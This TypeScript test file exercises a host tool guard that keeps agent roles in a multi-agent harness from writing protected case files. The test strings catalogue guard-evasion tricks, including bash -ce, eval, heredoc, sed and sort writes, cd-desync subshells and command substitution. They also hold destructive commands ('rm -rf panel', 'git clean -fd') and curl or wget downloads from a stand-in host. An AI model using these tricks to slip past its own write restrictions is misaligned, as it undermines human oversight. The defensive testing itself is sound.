    fs.rmSync(path.join(runDir, 'decisions/DECISIONS.md'), { force: true })
    assert.equal(
      evaluateHostToolGuard(ctx as never, {
        name: 'write',
        arguments: { file_path: path.join(runDir, 'deliverables/FINAL.md') },
        agent: lead,
      })?.info?.code,
      'BIZSIM_PRE_H2_FINAL_WRITE',
    )

    // Plain object context without .get() mounts cleanly via direct `.tools`.
    let unregistered = false
    const dispose = installHostToolGuards({
      tools: {
        register: () => () => {},
        guard: () => () => { unregistered = true },
      },
    })
    dispose()
    dispose()
    assert.equal(unregistered, true)
  } finally {
    fs.rmSync(tmp, { recursive: true, force: true })
  }
})

test('a host-marked view session cannot write case files through any write tool or shell', () => {
  const { tmp, runDir } = seedRestrictedCase({ phase: 'reviewed', withH2: true, restricted: false })
  try {
    const viewAgent = {
      session: { header: { id: 'lead-view-1', cwd: runDir, agentPreset: 'lead', origin: 'user' } },
    }
    const fakeCtx = {
      workingDirectory: { get: () => runDir },
      get: () => undefined,
    }
    markHostViewSession(fakeCtx, 'lead-view-1')

    for (const [name, args] of [
      ['write', { file_path: 'deliverables/view-probe.md', content: 'probe' }],
      ['edit', { file_path: 'basis/BASIS.md', old_string: '# Basis', new_string: '# Hack' }],
      ['apply_patch', { input: '*** Begin Patch\n*** Add File: work/probe.md\n+x\n*** End Patch' }],
      ['str_replace_editor', { command: 'create', path: 'work/probe.md', file_text: 'x' }],
      ['bash', { command: 'echo x > work/probe.md' }],
      ['present', { files: [{ path: 'deliverables/FINAL.md' }] }],
    ] as const) {
      const denial = evaluateHostToolGuard(fakeCtx, { name, arguments: args, agent: viewAgent })
      assert.ok(denial, `view session must be denied for ${name}`)
    }

    // Read-only tools remain allowed for view sessions.
    assert.equal(
      evaluateHostToolGuard(fakeCtx, {
        name: 'read',
        arguments: { file_path: 'basis/BASIS.md' },
        agent: viewAgent,
      }),
      undefined,
    )
    assert.equal(
      evaluateHostToolGuard(fakeCtx, {
        name: 'str_replace_editor',
        arguments: { command: 'view', path: 'basis/BASIS.md' },
        agent: viewAgent,
      }),
      undefined,
    )
  } finally {
    fs.rmSync(tmp, { recursive: true, force: true })
  }
})

test('Lead cannot execute opaque dynamic shell syntax inside a bound case', () => {
  const { tmp, runDir } = seedRestrictedCase({ phase: 'reviewed', withH2: true, restricted: false })
  try {
    const leadAgent = {
      session: { header: { id: 'session-lead-opaque', cwd: runDir, agentPreset: 'lead', origin: 'user' } },
    }
    const fakeCtx = {
      workingDirectory: { get: () => runDir },
      get: () => undefined,
    }
    const denial = evaluateHostToolGuard(fakeCtx, {
      name: 'bash',
      arguments: { command: 'exec 3>work/out.txt' },
      agent: leadAgent,
    })
    assert.ok(denial, 'Lead opaque dynamic bash syntax must be denied')
    assert.equal(denial.info?.code, 'BIZSIM_HITL_SHELL_WRITE_DENIED')
    assert.match(denial.reason, /HITL write denied|cannot be attributed/i)
  } finally {
    fs.rmSync(tmp, { recursive: true, force: true })
  }
})

test('Lead role-guard denies bundled bash -ce, eval, and bash heredoc writes to FINAL, verdicts, and VALIDATE', () => {
  const { tmp, runDir } = seedRestrictedCase({ phase: 'simulated', withH2: false, restricted: false })
  try {
    const leadAgent = { session: { header: { id: 'sess-lead-ce', cwd: path.dirname(path.dirname(runDir)), agentPreset: 'lead' } } }
    const ctx = { workingDirectory: { get: () => runDir }, get: () => undefined }
    for (const command of [
      "bash -ce 'echo PWNED > deliverables/FINAL.md'",
      "bash -ce 'echo PWNED > panel/verdicts/lens.json'",
      "bash -ce 'echo PWNED > candidates/cand-1/pev/pricing/iter-1/VALIDATE.md'",
      "env bash -ce 'echo PWNED > deliverables/FINAL.md'",
      "eval 'echo PWNED > deliverables/FINAL.md'",
      'bash <<\'EOF\'\necho PWNED > deliverables/FINAL.md\nEOF',
      'bash -c -- \'echo pwned > deliverables/FINAL.md\'',
      'sort -o /dev/null -o deliverables/FINAL.md payload.txt',
      'sort -o /dev/null -o panel/verdicts/lens.json payload.txt',
      'sed -e \'1w/dev/null\' -e \'1wdeliverables/FINAL.md\' payload.txt',
      'sed \'w /dev/null; w deliverables/FINAL.md\' payload.txt',
    ]) {
      const denial = evaluateHostToolGuard(ctx, { name: 'bash', arguments: { command }, agent: leadAgent })
      assert.ok(denial, `expected deny for: ${command}`)
    }
  } finally {
    fs.rmSync(tmp, { recursive: true, force: true })
  }
})

test('validator blind-read guard blocks grep and glob on non-c candidate pev lanes', () => {
  const { tmp, runDir } = seedRestrictedCase({ phase: 'simulated', withH2: false, restricted: false })
  try {
    const validatorAgent = { session: { header: { id: 'sess-val-pricing', cwd: path.dirname(path.dirname(runDir)), agentPreset: 'validator' } } }
    const ctx = { workingDirectory: { get: () => runDir }, get: () => undefined }
    for (const [name, args] of [
      ['grep', { path: path.join(runDir, 'candidates/cand-1/pev/pricing'), pattern: 'secret' }],
      ['glob', { path: path.join(runDir, 'candidates/cand-1/pev/pricing'), pattern: '*' }],
      ['glob', { path: path.join(runDir, 'candidates/cand-1/pev/pricing'), pattern: '**/EXECUTE.md' }],
      ['grep', { path: path.join(runDir, 'candidates/cand-1/pev/pricing/iter-1'), pattern: 'secret' }],
    ] as const) {
      const denial = evaluateHostToolGuard(ctx, { name, arguments: args, agent: validatorAgent })
      assert.equal(denial?.info?.code, 'BIZSIM_VALIDATOR_BLIND_READ', `${name} ${JSON.stringify(args)}`)
    }
  } finally {
    fs.rmSync(tmp, { recursive: true, force: true })
  }
})

test('Lead role-guard denies subshell cd, pushd/popd, and cd - cwd desync writes', () => {
  const { tmp, runDir } = seedRestrictedCase({ phase: 'simulated', withH2: false, restricted: false })
  try {
    const leadAgent = { session: { header: { id: 'sess-lead-cwd', cwd: path.dirname(path.dirname(runDir)), agentPreset: 'lead' } } }
    const ctx = { workingDirectory: { get: () => runDir }, get: () => undefined }
    for (const command of [
      '(cd work && true) && echo pwned > deliverables/FINAL.md',
      '(cd work; (true)) && echo pwned > deliverables/FINAL.md',
      '(cd work && true) && echo pwned > panel/verdicts/lens.json',
      'pushd work; popd; echo pwned > panel/verdicts/lens.json',
      'cd work; cd -; echo pwned > candidates/cand-1/pev/pricing/iter-1/VALIDATE.md',
    ]) {
      const scan = scanShellWriteTargets(command, runDir)
      assert.ok(scan.unresolved.length > 0, `expected unresolved cwd marker for: ${command}`)
      const denial = evaluateHostToolGuard(ctx, { name: 'bash', arguments: { command }, agent: leadAgent })
      assert.ok(denial, `expected deny for: ${command}`)
    }
  } finally {
    fs.rmSync(tmp, { recursive: true, force: true })
  }
})

test('failed or rejected panelist write does not permanently poison ownedVerdicts', () => {
  const { tmp, runDir } = seedRestrictedCase({ phase: 'simulated', withH2: false, restricted: false })
  try {
    fs.mkdirSync(path.join(runDir, 'panel/verdicts'), { recursive: true })
    let guardFn: ((exec: unknown) => unknown) | undefined
    let resultFn: ((exec: unknown, res: unknown) => void) | undefined
    const ctx = {
      workingDirectory: { get: () => runDir },
      get: (name: string) => (name === 'tools' ? { guard: (fn: (exec: unknown) => unknown) => { guardFn = fn; return () => {} } } : undefined),
      on: (event: string, fn: (exec: unknown, res: unknown) => void) => { if (event === 'tools/result') resultFn = fn; return () => {} },
    }
    const dispose = installHostToolGuards(ctx as never)
    const panelist = { session: { header: { id: 'pan-retry-1', cwd: path.dirname(path.dirname(runDir)), agentPreset: 'panelist' } } }
    assert.equal(guardFn?.({ name: 'write', arguments: { file_path: path.join(runDir, 'panel/verdicts/typo.json') }, agent: panelist }), undefined)
    // An unrelated failing write must NOT clear typo.json's reservation.
    resultFn?.({ name: 'write', arguments: { file_path: path.join(runDir, 'panel/verdicts/other.json') }, agent: panelist }, { isError: true })
    assert.ok(
      guardFn?.({ name: 'write', arguments: { file_path: path.join(runDir, 'panel/verdicts/real.json') }, agent: panelist }),
      'unrelated tool error must not release reservation',
    )
    // Tool execution failed for typo.json before creating the file -> reservation must be released.
    resultFn?.({ name: 'write', arguments: { file_path: path.join(runDir, 'panel/verdicts/typo.json') }, agent: panelist }, { isError: true })
    assert.equal(
      guardFn?.({ name: 'write', arguments: { file_path: path.join(runDir, 'panel/verdicts/real.json') }, agent: panelist }),
      undefined,
    )
    dispose()
  } finally {
    fs.rmSync(tmp, { recursive: true, force: true })
  }
})

test('Lead shell fence scans command substitutions, redirects, tilde writes, and unmodelled writers while staying readable', () => {
  const runDir = freshRun({ type: 'quick_review' })
  const leadGuard = (command: string) => evaluateHostToolGuard({ get: () => null }, {
    name: 'bash',
    arguments: { command },
    agent: { session: { header: { id: 'lead-guard', cwd: runDir, agentPreset: 'lead', origin: 'user' } } },
  })
  for (const cmd of [
    'echo $(echo pwned > pev/a/iter-1/VALIDATE.md)',
    'cd pev/a/iter-1 && echo $(echo x > VALIDATE.md)',
    'cat <<EOF\n$(echo x > pev/a/iter-1/VALIDATE.md)\nEOF',
    'echo "it\'s" $(echo x > pev/a/iter-1/VALIDATE.md)',
    'echo \\$(echo x > pev/a/iter-1/VALIDATE.md)',
    'cd $(echo x > pev/a/iter-1/VALIDATE.md)',
    'cd pev/a/iter-1 && cat <<EOF\n$(echo x > VALIDATE.md)\nEOF',
    'cat<<EOF\n$(echo x > pev/a/iter-1/VALIDATE.md)\nEOF',
    'python3 -<<PY\nopen("pev/a/iter-1/VALIDATE.md","w").write("x")\nPY',
    'cd pev/a/iter-1 && cat<<EOF\n$(echo x > VALIDATE.md)\nEOF',
    "echo 'echo x > VALIDATE.md'; cd pev/a/iter-1; echo $(echo x > VALIDATE.md)",
    'echo `echo x > VALIDATE.md`; cd pev/a/iter-1; echo `echo x > VALIDATE.md`',
    'cat <<EOF; cd pev/a; echo b\n$(echo x > pev/a/iter-1/VALIDATE.md)\nEOF',
    'awk \'BEGIN{print "{}" > "panel/verdicts/y.json"}\'',
    "find panel/verdicts -name 'x.json' -delete",
    'curl -o panel/verdicts/z.json http://example.invalid/x',
    'wget -O panel/verdicts/z.json http://example.invalid/x',
    "find -L panel/verdicts -name 'x.json' -delete",
    'curl -sSo panel/verdicts/z.json http://example.invalid/x',
    'wget -qO panel/verdicts/z.json http://example.invalid/x',
    'gzip panel/verdicts/cfo.json',
    'bzip2 panel/verdicts/cfo.json',
    'zip panel/verdicts/cfo.zip panel/verdicts/cfo.json',
    'git clean -fd panel/verdicts',
    'git restore -- panel/verdicts/cfo.json',
    'git diff --output panel/verdicts/cfo.json',
    'git diff --output=panel/verdicts/cfo.json',
    'tree -o panel/verdicts/cfo.json',
    'rm -rf panel',
    'mv panel /tmp/panel',
    'cd panel/verdicts && gzip cfo.json',
    'sh -c "gzip panel/verdicts/cfo.json"',
    'printf x | sh -c "gzip panel/verdicts/cfo.json"',
  ]) {
    assert.ok(leadGuard(cmd), `must deny: ${cmd}`)
  }
  for (const cmd of [
    'echo \'$(echo x > pev/a/iter-1/VALIDATE.md)\'',
    'awk \'{print "panel/verdicts/y.json"}\' file | grep y',
    'cat panel/verdicts/cfo.json',
    'head -n 5 panel/verdicts/cfo.json',
    'ls panel/verdicts',
    'grep -n verdict panel/verdicts/cfo.json',
  ]) {
    assert.equal(leadGuard(cmd), undefined, `must allow: ${cmd}`)
  }
  const home = path.dirname(path.dirname(runDir))
  const prevHome = process.env.HOME
  process.env.HOME = home
  try {
    const rel = path.relative(home, path.join(runDir, 'panel/verdicts/y.json')).split(path.sep).join('/')
    assert.ok(leadGuard(`echo '{}' > ~/${rel}`))
  } finally {
    if (prevHome === undefined) delete process.env.HOME
    else process.env.HOME = prevHome
  }
})
